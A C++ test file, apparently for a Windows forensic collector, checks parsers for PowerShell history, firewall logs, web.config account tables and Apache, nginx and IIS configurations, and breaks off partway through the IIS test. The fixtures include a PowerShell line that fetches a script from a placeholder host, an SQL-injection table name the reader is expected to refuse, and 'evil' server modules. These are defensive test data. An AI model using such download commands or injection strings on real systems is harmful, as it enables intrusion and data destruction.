/*! \file
 *  \brief Checks the decoders of the small file artefacts on inputs whose
 *  result is known: PowerShell history, setupapi.dev.log, recycle bin `$I`,
 *  hosts, Report.wer, Defender's MPLog, DetectionHistory and quarantine,
 *  Zone.Identifier, and the registry values of the second lot (TrustRecords,
 *  firewall rules, certificate Blob), the NTFS security descriptors of
 *  $Secure:$SDS, the NTFS boot sector and change journal header, and the
 *  volume serial of a shortcut, the DPAPI master key header and Preferred,
 *  the paths of User Shell Folders, and the reading of an SQLite database
 *  on a private copy, its write-ahead log replayed, a Chromium History and
 *  Firefox's places and form history.
 *
 *  Usage (runs under wine): file_artefacts_test.exe — every check;
 *  file_artefacts_test.exe --bmc <bcache22.bmc> [folder] — the tiles WAC
 *  decodes in a bitmap cache of the test VM, for bmc-tools to be confronted
 *  with, and written as images in the folder if one is given.
 *
 *  WHY THIS TEST. These formats are text or a few bytes, and a decoder that
 *  misses a case still gives valid JSON: a multi-line command cut in two, a
 *  section without its end, a `$I` path read past the file. Each case is
 *  written here from the format's description, with what must come out, and
 *  the hostile ones — a `$I` truncated, a length that lies — must be refused
 *  or bounded, never read beyond the bytes given.
 *
 *  Usage (runs under wine): file_artefacts_test.exe
 */
#include "powershell_history.h"
#include "setupapi_log.h"
#include "firewall_log.h"
#include <map>
#include "web_server.h"
#include "web_installations.h"
#include "boot_records.h"
#include "intune_logs.h"
#include "recycle_bin.h"
#include "hosts_file.h"
#include "reg_shimcache.h"
#include "error_reports.h"
#include "defender_history.h"
#include "defender_log.h"
#include "zone_identifiers.h"
#include "registry_lot2.h"
#include "security_descriptors.h"
#include "ntfs_volumes.h"
#include "recent_docs.h"
#include "dpapi_master_keys.h"
#include "user_shell_folders.h"
#include "sqlite_reader.h"
#include "web_client.h"
#include "browser_extensions.h"
#include "network.h"
#include "registry_large_values.h"
#include "wmi_large_values.h"
#include "file_headers.h"
#include "search_index.h"
#include "rdp_client.h"
#include "deleted_files.h"
#include "fat_volumes.h"
#include "mft.h"
#include "idList.h"
#include "portable_conversions.h"
#include "registry_lot3.h"
#include "activities_cache.h"
#include "users.h"
#include "local_groups.h"
#include "security_hive.h"
#include "cloud_identity.h"
#include "account_names.h"
#include "dns_server.h"
#include "dhcp_server.h"
#include "rdp_server.h"
#include "thumbcache.h"
#include "reg_amcache.h"
#include "events.h"
#include "evt.h"
#include "evtx.h"
#include "running_machine.h"
#include "context.h"
#include "srum.h"
#include "trans_id.h"
#include "event_roles.h"
#include "wmi_persistence.h"
#include "persistence.h"
#include "services.h"
#include "bits_jobs.h"
#include "scheduledTasks.h"
#include "reg_userassists.h"
#include "xml_light.h"
#include "oleparser.h"
#include "emails.h"
#include "mbox_mail.h"
#include "wevt.h"
#include "sessions.h"
#include "system.h"
#include "quickdigest5.h"
#include "ie_index_dat.h"
#include "jumplist_custom.h"
#include "conversions.h"
#include "prefetchs.h"
#include "conversions.h"
#include "registry_common.h"
#include "sqlite3.h"
#include "sha.h"
#include "processes.h"
#include <filesystem>
#include <fstream>
#include "guard_page.h"
#include <cstdio>
#include <cstring>
#include <cwchar>

AppliConf conf; //!< WAC's global configuration, which tools.cpp references

namespace {

unsigned long long g_checks = 0, g_failures = 0;

//! Records one check, printing the failures.
void check(bool ok, const char* what) {
	++g_checks;
	if (!ok && ++g_failures <= 30) std::printf("  FAILED  %s\n", what);
}

//! A FILETIME as one 64-bit number.
unsigned long long value(const FILETIME& f) { return ((unsigned long long)f.dwHighDateTime << 32) | f.dwLowDateTime; }

//! Appends a 64-bit little-endian value.
void put64(std::vector<uint8_t>& b, uint64_t v) { for (int i = 0; i < 8; ++i) b.push_back((uint8_t)(v >> (8 * i))); }

//! Appends a UTF-16LE text, without its terminating zero.
void putWide(std::vector<uint8_t>& b, const std::wstring& s) {
	for (wchar_t c : s) { b.push_back((uint8_t)(c & 0xFF)); b.push_back((uint8_t)(c >> 8)); }
}

void powershell() {
	const std::vector<PowerShellCommand> c = parsePowerShellHistory(
		L"whoami\r\n\r\nGet-Process |`\r\n  Where-Object CPU -gt 10\r\nInvoke-WebRequest http://x/a.ps1`");
	check(c.size() == 3, "powershell: 3 commands, the blank line not one");
	check(c.size() == 3 && c[0].command == L"whoami" && c[0].number == 1 && c[0].line == 1, "powershell: first command");
	check(c.size() == 3 && c[1].command == L"Get-Process |`\n  Where-Object CPU -gt 10" && c[1].line == 3,
	      "powershell: a command continued by a backtick joined, its first line kept");
	check(c.size() == 3 && c[2].command == L"Invoke-WebRequest http://x/a.ps1`" && c[2].number == 3,
	      "powershell: a last command left open is still a command");
	check(parsePowerShellHistory(L"").empty(), "powershell: an empty file has no command");
}

void firewallLog() {
	/* The header Windows 11 writes (pid added since Windows 10), a dropped
	   inbound connection behind the zeros Windows leaves where it reopened
	   the file, and an allowed outbound one; a line before the header, and a
	   field without value. The zeros go in by length: a literal stops at them. */
	const std::wstring text = std::wstring(
		L"stray line\r\n"
		L"#Version: 1.5\r\n#Software: Microsoft Windows Firewall\r\n#Time Format: Local\r\n"
		L"#Fields: date time action protocol src-ip dst-ip src-port dst-port size tcpflags tcpsyn tcpack tcpwin icmptype icmpcode info path pid\r\n"
		L"\r\n") + std::wstring(4, L'\0') +
		L"2026-10-24 15:01:02 DROP TCP 192.168.1.20 192.168.1.10 51234 445 52 S 1234567 0 64240 - - - RECEIVE 4\r\n"
		L"2026-10-24 15:01:03 ALLOW UDP 192.168.1.10 8.8.8.8 60000 53 0 - - - - - - - SEND 1312\r\n"
		L"2026-02-31 00:00:00 ALLOW TCP 10.0.0.1 10.0.0.2 1 2 0 - - - - - - - SEND 1\r\n";
	const std::vector<W3cLogEntry> e = parseFirewallLog(text,
		L"C:\\Windows\\System32\\LogFiles\\Firewall\\pfirewall.log");
	check(e.size() == 3, "firewall log: 3 lines after the header, the line before it skipped");
	if (e.size() != 3) return;
	auto field = [](const W3cLogEntry& x, const wchar_t* key) {
		for (const auto& [k, v] : x.fields) if (k == key) return v;
		return std::wstring();
	};
	FILETIME expected;
	check(iso8601UtcToFiletime(L"2026-10-24T15:01:02Z", expected) && value(e[0].time) == value(expected) && e[0].timeAsStored.empty(),
	      "firewall log: local date and time read, behind the zeros Windows left before them");
	check(e[0].line == 7 && e[1].line == 8, "firewall log: lines counted from 1, the empty one included");
	check(field(e[0], L"Action") == L"DROP" && field(e[0], L"SourceAddress") == L"192.168.1.20"
	      && field(e[0], L"DestinationPort") == L"445" && field(e[0], L"Direction") == L"RECEIVE" && field(e[0], L"ProcessId") == L"4",
	      "firewall log: the fields named by #Fields:");
	check(field(e[1], L"TcpFlags").empty() && e[1].fields.size() == 9, "firewall log: a \"-\" left out");
	check(value(e[2].time) == 0 && e[2].timeAsStored == L"2026-02-31 00:00:00", "firewall log: an impossible date given as stored");
	check(parseFirewallLog(L"2026-10-24 15:01:02 DROP TCP\r\n", L"x").empty(), "firewall log: no line without a #Fields: header");
}

/*! A site's web.config and database (B-035, lot 2): the database file each
 *  connection string names, an encrypted section said and not decoded, the
 *  scheme of a password hash told by its form, and the account rows of an
 *  SQLite database — only the tables whose name says accounts and that have
 *  a password column, an empty value left out, a table whose name could
 *  carry SQL refused. */
void iisApplicationData() {
	const std::wstring site = L"C:\\inetpub\\wwwroot";
	check(connectionDatabaseFile(L"Data Source=|DataDirectory|\\wac-app.db;Version=3;", site) == L"C:\\inetpub\\wwwroot\\App_Data\\wac-app.db"
	      && connectionDatabaseFile(L"data source = \"D:\\data\\shop;v2.sqlite\" ; Pooling=true", site) == L"D:\\data\\shop;v2.sqlite"
	      && connectionDatabaseFile(L"Driver={Microsoft Access Driver (*.mdb)};Dbq=C:\\db\\old.mdb;", site) == L"C:\\db\\old.mdb"
	      && connectionDatabaseFile(L"Server=sql01;Database=shop;User ID=web;Password=secret;", site).empty()
	      && connectionDatabaseFile(L"Data Source=app.db", site).empty()
	      && connectionDatabaseFile(L"Data Source=\\\\files\\share\\app.db", site).empty(),
	      "web.config: the database file of each connection string — |DataDirectory|, quoted with a ';', Access's Dbq; none for a server, a relative path, a share");
	const std::vector<IisConnectionString> strings = parseConnectionStrings(
		L"<?xml version=\"1.0\"?><configuration><connectionStrings>"
		L"<add name=\"app\" connectionString=\"Data Source=|DataDirectory|\\wac-app.db\" providerName=\"System.Data.SQLite\" />"
		L"<add name=\"shop\" connectionString=\"Server=sql01;Database=shop;Password=secret\" />"
		L"</connectionStrings></configuration>", L"C:\\inetpub\\wwwroot\\web.config", site);
	check(strings.size() == 2 && strings[0].name == L"app" && strings[0].providerName == L"System.Data.SQLite"
	      && strings[0].databaseFile == L"C:\\inetpub\\wwwroot\\App_Data\\wac-app.db"
	      && strings[1].connectionString == L"Server=sql01;Database=shop;Password=secret" && strings[1].databaseFile.empty(),
	      "web.config: each connection string as written, its database file resolved");
	const std::vector<IisConnectionString> sealed = parseConnectionStrings(
		L"<configuration><connectionStrings configProtectionProvider=\"RsaProtectedConfigurationProvider\">"
		L"<EncryptedData><CipherData><CipherValue>AAAA</CipherValue></CipherData></EncryptedData>"
		L"</connectionStrings></configuration>", L"C:\\inetpub\\wwwroot\\web.config", site);
	check(sealed.size() == 1 && sealed[0].protectedBy == L"RsaProtectedConfigurationProvider" && sealed[0].connectionString.empty(),
	      "web.config: an encrypted section said by its provider, not decoded");
	IisConnectionString neighbour;
	neighbour.databaseFile = L"C:\\inetpub\\wwwroot2\\a.db";
	check(externalDatabases(strings, { site }).empty() && externalDatabases({ neighbour }, { site }).size() == 1,
	      "web.config: a database inside the site's folder comes with it; one in a folder of a similar name does not");

	check(passwordHashFormat(L"$P$BZlPX7NIx8MYpXokBW2AGsN7i.aUOt0") == L"phpass"
	      && passwordHashFormat(L"$2y$10$abcdefghijklmnopqrstuuJ1Xb0fYfXq3Ql2o1n3m4p5q6r7s8t9u") == L"bcrypt"
	      && passwordHashFormat(L"$wp$2y$10$abcdefghijklmnopqrstuu") == L"bcrypt (WordPress 6.8)"
	      && passwordHashFormat(L"pbkdf2_sha256$600000$salt$hash=") == L"PBKDF2-SHA256 (Django)"
	      && passwordHashFormat(L"AQAAAAIAAYagAAAAEJ3b") == L"PBKDF2 (ASP.NET Core Identity v3)"
	      && passwordHashFormat(L"5f4dcc3b5aa765d61d8327deb882cf99") == L"unsalted 128-bit digest (MD5?)"
	      && passwordHashFormat(L"secret").empty() && passwordHashFormat(L"5f4dcc3b5aa765d61d8327deb882cf9").empty(),
	      "password hash: the scheme told by its prefix, a bare digest by its size; anything else unnamed");

	const std::filesystem::path root = std::filesystem::temp_directory_path() / L"wac-web-accounts-test";
	std::error_code ec;
	std::filesystem::remove_all(root, ec);
	std::filesystem::create_directories(root / L"exhibit", ec);
	conf._outputDir = (root / L"output").wstring();
	const std::filesystem::path db = root / L"exhibit" / L"wac-app.db";
	sqlite3* writer = nullptr;
	sqlite3_open_v2(encodeText(db.wstring()).c_str(), &writer, SQLITE_OPEN_READWRITE | SQLITE_OPEN_CREATE, nullptr);
	sqlite3_exec(writer,
		"CREATE TABLE wp_users(ID INTEGER PRIMARY KEY, user_login TEXT, user_pass TEXT, user_email TEXT, user_registered TEXT);"
		"INSERT INTO wp_users VALUES(1, 'admin', '$P$BZlPX7NIx8MYpXokBW2AGsN7i.aUOt0', 'admin@wac.invalid', '2026-10-31 12:00:00');"
		"INSERT INTO wp_users VALUES(2, 'wacintruder', '$2y$10$abcdefghijklmnopqrstuu', '', NULL);"
		"CREATE TABLE user_settings_user(id INTEGER, theme TEXT);"
		"INSERT INTO user_settings_user VALUES(1, 'dark');"
		"CREATE TABLE \"evil\"\"; DROP TABLE wp_users; --users\"(password TEXT);"
		"INSERT INTO \"evil\"\"; DROP TABLE wp_users; --users\" VALUES('x');"
		"CREATE TABLE posts(id INTEGER, password TEXT);"
		"CREATE TABLE \"app users\"(login TEXT, password TEXT);"
		"INSERT INTO \"app users\" VALUES('spaced', '$P$Bspaced');",
		nullptr, nullptr, nullptr);
	sqlite3_close(writer);
	const std::vector<Json> rows = readApplicationAccounts(db.wstring(), L"C:\\inetpub\\wwwroot\\App_Data\\wac-app.db");
	std::vector<std::wstring> texts;
	for (const Json& r : rows) texts.push_back(r.dump());
	auto has = [&](size_t i, const std::wstring& part) { return i < texts.size() && texts[i].find(part) != std::wstring::npos; };
	check(rows.size() == 2 && has(0, L"\"Table\": \"wp_users\"") && has(0, L"\"PasswordColumn\": \"user_pass\"")
	      && has(0, L"\"HashFormat\": \"phpass\"") && has(0, L"\"Column\": \"user_login\",\n\t\t\t\"Value\": \"admin\"")
	      && has(0, L"\"Column\": \"ID\",\n\t\t\t\"Value\": 1")
	      && has(0, L"\"Value\": \"2026-10-31 12:00:00\"") && has(1, L"\"HashFormat\": \"bcrypt\"")
	      && !has(1, L"user_email") && !has(1, L"user_registered"),
	      "accounts: the rows of the account table, hash and scheme, an empty or NULL value left out");
	check(std::none_of(texts.begin(), texts.end(), [](const std::wstring& t) { return t.find(L"theme") != std::wstring::npos || t.find(L"evil") != std::wstring::npos
	                                                                         || t.find(L"spaced") != std::wstring::npos; }),
	      "accounts: a table without password column, or whose name could carry SQL, not read");
	check(readApplicationAccounts((root / L"output").wstring() + L"\\none.db", L"C:\\none.db").empty(),
	      "accounts: a file that is no SQLite database gives none");
	std::filesystem::remove_all(root, ec);
}

/*! Apache, nginx and the database engines (B-035, lot 3), from configurations
 *  as those products ship them and log lines in their own documentation's
 *  layouts: what services and folders name, Define and Include followed, a
 *  loop stopped, each log's date. */
void webInstallationsFromTheirFiles() {
	check(commandWords(L"\"C:\\Apache24\\bin\\httpd.exe\" -k runservice") == std::vector<std::wstring>{ L"C:\\Apache24\\bin\\httpd.exe", L"-k", L"runservice" }
	      && commandWords(L"mysqld.exe --defaults-file=\"C:\\a b\\my.ini\" MySQL80") == std::vector<std::wstring>{ L"mysqld.exe", L"--defaults-file=C:\\a b\\my.ini", L"MySQL80" },
	      "service command: quotes out, a backslash literal, one word for --name=\"a b\"");
	check(folderHolds(L"C:\\inetpub\\wwwroot", L"C:\\INETPUB\\wwwroot\\a.db") && folderHolds(L"C:\\a", L"C:\\a")
	      && !folderHolds(L"C:\\inetpub\\wwwroot", L"C:\\inetpub\\wwwroot2\\a.db"), "a folder holds its own paths, not a neighbour's of a similar name");

	const std::vector<WebServiceEntry> services = {
		{ L"Apache2.4", L"\"C:\\Apache24\\bin\\httpd.exe\" -k runservice", L"" },
		{ L"nginx", L"C:\\tools\\nssm.exe", L"C:\\srv\\nginx\\nginx.exe -p C:\\srv\\web" },
		{ L"Spooler", L"%SystemRoot%\\System32\\spoolsv.exe", L"" } };
	const WebFolderLister folders = [](const std::wstring& folder) -> std::vector<std::wstring> {
		if (folder == L"C:\\") return { L"Apache24", L"nginx-1.28.0", L"xampp", L"Windows" };
		if (folder == L"C:\\Program Files (x86)\\Apache Software Foundation") return { L"Apache2.2" };
		return {};
	};
	const std::vector<WebCandidate> candidates = webCandidates(services, folders, L"C:");
	auto rootOf = [&](size_t i) { return i < candidates.size() ? candidates[i].root : L""; };
	check(candidates.size() == 5 && rootOf(0) == L"C:\\Apache24" && candidates[0].source == L"service Apache2.4"
	      && candidates[0].configFile == L"C:\\Apache24\\conf\\httpd.conf"
	      && rootOf(1) == L"C:\\srv\\web" && candidates[1].product == L"nginx" && candidates[1].configFile == L"C:\\srv\\web\\conf\\nginx.conf"
	      && rootOf(2) == L"C:\\nginx-1.28.0" && candidates[2].source == L"folder"
	      && rootOf(3) == L"C:\\xampp\\apache" && rootOf(4) == L"C:\\Program Files (x86)\\Apache Software Foundation\\Apache2.2",
	      "web servers: by service (NSSM's Application, nginx's -p), by folder; a root once");

	const std::vector<WebServiceEntry> engines = {
		{ L"MariaDB", L"\"C:\\mariadb\\bin\\mariadbd.exe\" \"--defaults-file=C:\\mariadb\\data\\my.ini\" \"MariaDB\"", L"" },
		{ L"MySQL57", L"C:\\mysql\\bin\\mysqld.exe MySQL57", L"" },
		{ L"postgresql-x64-16", L"\"C:/pgsql/bin/pg_ctl.exe\" runservice -N \"postgresql-x64-16\" -D \"C:/pgsql/data\" -w", L"" } };
	const std::vector<DatabaseEngine> found = databaseEngines(engines);
	check(found.size() == 3 && found[0].product == L"MySQL or MariaDB" && found[0].configFile == L"C:\\mariadb\\data\\my.ini" && found[0].dataFolder.empty()
	      && found[1].dataFolder == L"C:\\mysql\\data"
	      && found[2].product == L"PostgreSQL" && found[2].dataFolder == L"C:\\pgsql\\data" && found[2].configFile == L"C:\\pgsql\\data\\postgresql.conf",
	      "engines: mariadbd.exe and mysqld.exe alike, option file or default folder; pg_ctl's -D");
	check(mysqlDataFolder(L"[client]\r\ndatadir=C:/wrong\r\n[mysqld]\r\nport=3306\r\ndatadir=C:/mariadb/data\r\n") == L"C:\\mariadb\\data"
	      && mysqlDataFolder(L"[mysqld]\ndatadir = \"C:\\\\Program Files\\\\MariaDB\\\\data\\\\\"\n") == L"C:\\Program Files\\MariaDB\\data"
	      && mysqlDataFolder(L"[client]\ndatadir=C:/wrong\n").empty(),
	      "my.ini: datadir of the server's section only, slashes and doubled backslashes");

	std::map<std::wstring, std::wstring> texts = {
		{ L"C:\\Apache24\\conf\\httpd.conf",
		  L"Define SRVROOT \"c:/Apache24\"\r\nServerRoot \"${SRVROOT}\"\r\nListen 8081\r\n# Listen 9999\r\n"
		  L"LoadModule rewrite_module modules/mod_rewrite.so\r\nLoadModule evil_module \"C:/temp/mod_evil.so\"\r\n"
		  L"ServerName www.wac.invalid:8081\r\nDocumentRoot \"${SRVROOT}/htdocs\"\r\n"
		  L"ScriptAlias /cgi-bin/ \"${SRVROOT}/cgi-bin/\"\r\nErrorLog \"logs/error.log\"\r\n"
		  L"<IfModule log_config_module>\r\n    CustomLog \"logs/access.log\" common\r\n    CustomLog \"|bin/rotatelogs.exe x\" common\r\n</IfModule>\r\n"
		  L"Include conf/extra/*.conf\r\nIncludeOptional conf/none/*.conf\r\nInclude C:/elsewhere/gone.conf\r\n" },
		{ L"C:\\Apache24\\conf\\extra\\vhosts.conf",
		  L"<VirtualHost *:8081>\r\n  ServerName shop.wac.invalid\r\n  ServerAlias \\\r\n     a.wac.invalid b.wac.invalid\r\n"
		  L"  DocumentRoot D:/shop\r\n  ErrorLog logs/shop-error.log\r\n  CustomLog logs/shop-access.log combined\r\n</VirtualHost>\r\n"
		  L"Include conf/extra/vhosts.conf\r\n" },
		{ L"C:\\nginx\\conf\\nginx.conf",
		  L"load_module modules/ngx_evil.dll;\nerror_log logs/main-error.log;\nhttp {\n  include mime.types;\n"
		  L"  access_log logs/main-access.log combined;\n  include sites/*.conf;\n  server {\n    listen 8083;\n    server_name a.wac.invalid \"b.wac.invalid\";\n"
		  L"    # root C:/commented;\n    location / { root html; }\n    location /up/ { alias C:/uploads/; }\n"
		  L"    access_log off;\n  }\n}\n" },
		{ L"C:\\nginx\\conf\\mime.types", L"types { text/html html; }\n" },
		{ L"C:\\nginx\\conf\\sites\\shop.conf", L"server { listen 8084; root D:/shop; error_log logs/shop.log warn; access_log syslog:server=x; }\n" } };
	WebConfigFiles files;
	files.read = [&](const std::wstring& path, std::wstring& text) {
		// Case ignored, as on Windows: Apache's own httpd.conf writes "c:/Apache24".
		for (const auto& [name, content] : texts)
			if (toLower(name) == toLower(path)) { text = content; return true; }
		return false;
	};
	files.matches = [&](const std::wstring& pattern) -> std::vector<std::wstring> {
		if (toLower(pattern) == L"c:\\apache24\\conf\\extra\\*.conf") return { L"C:\\Apache24\\conf\\extra\\vhosts.conf" };
		if (toLower(pattern) == L"c:\\apache24\\conf\\extra\\vhosts.conf") return { L"C:\\Apache24\\conf\\extra\\vhosts.conf" };
		if (pattern == L"C:\\nginx\\conf\\mime.types") return { pattern };
		if (pattern == L"C:\\nginx\\conf\\sites\\*.conf") return { L"C:\\nginx\\conf\\sites\\shop.conf" };
		return {};
	};
	const WebInstallation apache = parseApacheConfiguration(WebCandidate{ L"Apache", L"C:\\Apache24", L"C:\\Apache24\\conf\\httpd.conf", L"folder" }, files);
	check(apache.hosts.size() == 2 && apache.root == L"c:\\Apache24" && apache.hosts[0].listen == std::vector<std::wstring>{ L"8081" }
	      && apache.hosts[0].documentRoots == std::vector<std::wstring>{ L"c:\\Apache24\\htdocs", L"c:\\Apache24\\cgi-bin" }
	      && apache.hosts[0].accessLogs == std::vector<std::wstring>{ L"c:\\Apache24\\logs\\access.log" }
	      && apache.hosts[0].errorLogs == std::vector<std::wstring>{ L"c:\\Apache24\\logs\\error.log" },
	      "httpd.conf: Define expanded, a comment skipped, a pipe left out, a section's content read");
	check(apache.modules.size() == 2 && apache.modules[1].first == L"evil_module" && apache.modules[1].second == L"C:\\temp\\mod_evil.so"
	      && apache.notRead == std::vector<std::wstring>{ L"C:\\elsewhere\\gone.conf" },
	      "httpd.conf: the modules and where they load from; an Include not in the collection said, an IncludeOptional's empty wildcard not");
	check(apache.hosts.size() == 2 && apache.hosts[1].file == L"C:\\Apache24\\conf\\extra\\vhosts.conf" && apache.hosts[1].listen == std::vector<std::wstring>{ L"*:8081" }
	      && apache.hosts[1].serverNames == std::vector<std::wstring>{ L"shop.wac.invalid", L"a.wac.invalid", L"b.wac.invalid" }
	      && apache.hosts[1].documentRoots == std::vector<std::wstring>{ L"D:\\shop" } && apache.hosts[1].accessLogs == std::vector<std::wstring>{ L"c:\\Apache24\\logs\\shop-access.log" },
	      "httpd.conf: a virtual host of an included file, a continued line; a file including itself read once");
	const WebInstallation nginx = parseNginxConfiguration(WebCandidate{ L"nginx", L"C:\\nginx", L"C:\\nginx\\conf\\nginx.conf", L"folder" }, files);
	check(nginx.hosts.size() == 3 && nginx.modules.size() == 1 && nginx.modules[0].second == L"C:\\nginx\\modules\\ngx_evil.dll"
	      && nginx.hosts[0].errorLogs == std::vector<std::wstring>{ L"C:\\nginx\\logs\\main-error.log" } && nginx.hosts[0].accessLogs == std::vector<std::wstring>{ L"C:\\nginx\\logs\\main-access.log" },
	      "nginx.conf: load_module, the logs of the http level");
	check(nginx.hosts.size() == 3 && nginx.hosts[1].listen == std::vector<std::wstring>{ L"8084" } && nginx.hosts[1].documentRoots == std::vector<std::wstring>{ L"D:\\shop" }
	      && nginx.hosts[1].errorLogs == std::vector<std::wstring>{ L"C:\\nginx\\logs\\shop.log" } && nginx.hosts[1].accessLogs.empty()
	      && nginx.hosts[2].serverNames == std::vector<std::wstring>{ L"a.wac.invalid", L"b.wac.invalid" }
	      && nginx.hosts[2].documentRoots == std::vector<std::wstring>{ L"C:\\nginx\\html", L"C:\\uploads" } && nginx.hosts[2].accessLogs.empty(),
	      "nginx.conf: a server of an included file, locations' root and alias, a comment skipped, off and syslog left out");
	check(parseApacheConfiguration(WebCandidate{ L"Apache", L"C:\\none", L"C:\\none\\conf\\httpd.conf", L"folder" }, files).hosts.empty(),
	      "a folder of the right name without configuration holds no server");

	FILETIME expected;
	auto instant = [](const FILETIME& f) { return ((unsigned long long)f.dwHighDateTime << 32) | f.dwLowDateTime; };
	auto text = [](const W3cLogEntry& e, const std::wstring& key) {
		for (const auto& [k, v] : e.fields) if (k == key) return v;
		return std::wstring();
	};
	const W3cLogEntry combined = parseAccessLogLine(L"10.0.2.2 - bob [01/Nov/2026:12:30:05 +0100] \"GET /a.php?id=1 HTTP/1.1\" 200 512 \"http://r.invalid/\" \"Mozilla \\\"x\\\"\"", L"f", 7);
	check(iso8601UtcToFiletime(L"2026-11-01T11:30:05Z", expected) && instant(combined.time) == instant(expected) && combined.zone == W3cTime::Utc
	      && text(combined, L"ClientAddress") == L"10.0.2.2" && text(combined, L"UserName") == L"bob" && text(combined, L"Identity").empty()
	      && text(combined, L"Method") == L"GET" && text(combined, L"UriStem") == L"/a.php" && text(combined, L"UriQuery") == L"id=1"
	      && text(combined, L"Status") == L"200" && text(combined, L"BytesSent") == L"512" && text(combined, L"Referer") == L"http://r.invalid/"
	      && text(combined, L"UserAgent") == L"Mozilla \"x\"" && combined.line == 7,
	      "access log, combined: the date to UTC by its own offset, an escaped quote, each field");
	const W3cLogEntry common = parseAccessLogLine(L"::1 - - [01/Jul/2026:00:10:00 -0430] \"\\x16\\x03\" 400 -", L"f", 1);
	check(iso8601UtcToFiletime(L"2026-07-01T04:40:00Z", expected) && instant(common.time) == instant(expected)
	      && text(common, L"Status") == L"400" && text(common, L"BytesSent").empty() && !text(common, L"Request").empty(),
	      "access log, common: a negative offset, a garbled request as it came, no size");
	const W3cLogEntry other = parseAccessLogLine(L"{\"json\": true}", L"f", 2);
	check(other.time.dwLowDateTime == 0 && text(other, L"Raw") == L"{\"json\": true}", "access log: another format given raw, never dropped");

	const W3cLogEntry v22 = parseErrorLogLine(L"[Wed Oct 11 14:32:52 2000] [error] [client 127.0.0.1] client denied by server configuration: /a", L"f", 1);
	check(iso8601UtcToFiletime(L"2000-10-11T14:32:52Z", expected) && instant(v22.time) == instant(expected) && v22.zone == W3cTime::Local
	      && text(v22, L"Level") == L"error" && text(v22, L"ClientAddress") == L"127.0.0.1" && text(v22, L"Message") == L"client denied by server configuration: /a",
	      "error log, Apache 2.2");
	const W3cLogEntry v24 = parseErrorLogLine(L"[Fri Sep 09 10:42:29.902022 2011] [core:error] [pid 35708:tid 4328636416] [client 72.15.99.187] File does not exist: /a", L"f", 1);
	check(iso8601UtcToFiletime(L"2011-09-09T10:42:29.902022Z", expected) && instant(v24.time) == instant(expected)
	      && text(v24, L"Module") == L"core" && text(v24, L"Level") == L"error" && text(v24, L"ProcessId") == L"35708" && text(v24, L"ThreadId") == L"4328636416"
	      && text(v24, L"ClientAddress") == L"72.15.99.187" && text(v24, L"Message") == L"File does not exist: /a",
	      "error log, Apache 2.4: microseconds, module, process and thread");
	const W3cLogEntry escaped = parseErrorLogLine(L"[Sun Nov 01 13:26:24.688874 2026] [core:notice] [pid 5152:tid 340] AH00094: Command line: 'C:\\\\Apache24\\\\bin\\\\httpd.exe \\\"x\\\" \\x0a'", L"f", 1);
	check(text(escaped, L"Message") == L"AH00094: Command line: 'C:\\Apache24\\bin\\httpd.exe \"x\" \\x0a'",
	      "error log, Apache: its escaping of backslashes and quotes undone, \\xHH as written");
	const W3cLogEntry ngx = parseErrorLogLine(L"2026/11/01 12:30:05 [error] 1234#5678: *9 open() \"C:/nginx/html/x\" failed (2: not found), client: 10.0.2.2", L"f", 1);
	check(iso8601UtcToFiletime(L"2026-11-01T12:30:05Z", expected) && instant(ngx.time) == instant(expected) && text(ngx, L"Level") == L"error"
	      && text(ngx, L"ProcessId") == L"1234" && text(ngx, L"ThreadId") == L"5678" && text(ngx, L"Message").compare(0, 9, L"*9 open()") == 0,
	      "error log, nginx");
	check(text(parseErrorLogLine(L"PHP Warning: something", L"f", 3), L"Raw") == L"PHP Warning: something", "error log: another line given raw, never dropped");
}

/*! IIS's applicationHost.config, as IIS 10 writes it: a site whose root
 *  is written with a variable and logs with siteDefaults', a second whose
 *  own logFile names a directory and whose application is a volume's root;
 *  a pool with its identity; a native module. Then a W3C log as IIS writes
 *  it (UTC, no "#Time Format:"), and HTTP.sys's. */
void iisConfigurationAndLogs() {
	const std::wstring drive = conf.systemDrive.substr(0, 2);
	const IisConfiguration c = parseIisConfiguration(
		L"<?xml version=\"1.0\" encoding=\"UTF-8\"?>\r\n<configuration>\r\n"
		L"<system.applicationHost>\r\n"
		L"<applicationPools><add name=\"DefaultAppPool\" managedRuntimeVersion=\"\">"
		L"<processModel identityType=\"LocalSystem\" /></add></applicationPools>\r\n"
		L"<configHistory path=\"D:\\history\" />\r\n"
		L"<sites>\r\n"
		L"<site name=\"Default Web Site\" id=\"1\">"
		L"<application path=\"/\"><virtualDirectory path=\"/\" physicalPath=\"%SystemDrive%\\inetpub\\wwwroot\" /></application>"
		L"<bindings><binding protocol=\"http\" bindingInformation=\"*:80:\" /></bindings></site>\r\n"
		L"<site name=\"Second\" id=\"7\">"
		L"<application path=\"/\" applicationPool=\"DefaultAppPool\"><virtualDirectory path=\"/\" physicalPath=\"C:\\\" /></application>"
		L"<logFile directory=\"D:\\weblogs\" /></site>\r\n"
		L"<siteDefaults><logFile logFormat=\"W3C\" directory=\"%SystemDrive%\\inetpub\\logs\\LogFiles\" /></siteDefaults>\r\n"
		L"</sites>\r\n</system.applicationHost>\r\n"
		L"<system.webServer><globalModules><add name=\"WacModule\" image=\"C:\\wactest\\wac-module.dll\" /></globalModules></system.webServer>\r\n"
		L"</configuration>\r\n", L"C:\\Windows\\System32\\inetsrv\\config\\applicationHost.config");
	check(c.sites.size() == 2 && c.pools.size() == 1 && c.modules.size() == 1, "IIS: two sites, a pool, a module read");
	if (c.sites.size() != 2 || c.pools.size() != 1 || c.modules.size() != 1) return;
	check(c.sites[0].site.attribute(L"Name") == L"Default Web Site" && c.sites[0].bindings.size() == 1
	      && c.sites[0].bindings[0].attribute(L"BindingInformation") == L"*:80:",
	      "IIS: a site's attributes and binding, by their JSON key");
	check(c.sites[0].logFolder == drive + L"\\inetpub\\logs\\LogFiles\\W3SVC1" && c.sites[1].logFolder == L"D:\\weblogs\\W3SVC7",
	      "IIS: a site's logs in siteDefaults' directory, or its own, then W3SVC<id>");
	check(c.pools[0].first.attribute(L"Name") == L"DefaultAppPool" && c.pools[0].first.attribute(L"ManagedRuntimeVersion").empty()
	      && c.pools[0].second.attribute(L"IdentityType") == L"LocalSystem",
	      "IIS: a pool, its identity; an empty attribute left out");
	check(c.modules[0].attribute(L"Image") == L"C:\\wactest\\wac-module.dll", "IIS: a native module and its DLL");
	check(c.historyFolder == L"D:\\history", "IIS: configHistory's path");
	const IisSources s = iisSources(c);
	check(s.siteFolders.size() == 1 && s.siteFolders[0] == drive + L"\\inetpub\\wwwroot",
	      "IIS: the site's root resolved, a volume's root not taken");
